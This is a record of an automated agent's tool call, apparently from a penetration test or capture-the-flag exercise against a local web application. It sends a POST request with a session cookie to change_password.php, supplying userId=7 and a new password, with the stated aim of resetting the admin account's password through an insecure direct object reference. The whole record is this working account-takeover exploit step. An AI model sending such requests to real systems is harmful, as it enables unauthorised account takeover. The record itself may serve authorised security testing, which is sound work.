# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, if success:true then reset userId=7 (admin) password successfully","directly_call_identifier":"idor_change_password_userid7_admin","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g","method":"POST","post-params":"oldPassword=Test123!\u0026newPassword=AdminPass1!\u0026confirmPassword=AdminPass1!\u0026userId=7","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32855/api/change_password.php"}}
```

